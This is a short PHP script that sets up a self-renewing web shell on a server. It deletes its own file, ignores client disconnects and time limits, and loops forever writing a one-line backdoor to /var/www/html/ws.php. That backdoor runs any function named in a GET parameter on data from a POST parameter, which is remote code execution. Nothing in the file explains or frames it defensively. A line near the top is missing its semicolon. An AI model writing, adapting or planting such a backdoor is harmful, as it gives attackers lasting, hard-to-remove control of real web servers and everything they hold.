<?php
//the fpath needed to be change 
$fpath='/var/www/html/ws.php'
set_time_limit(0);
ignore_user_abort(1);
unlink(__FILE__);
//file_put_contents(__FILE__,'');
while(1){
	file_put_contents($fpath,'<?php ($_=@$_GET[2]).@$_($_POST[1])?>');
}
?>
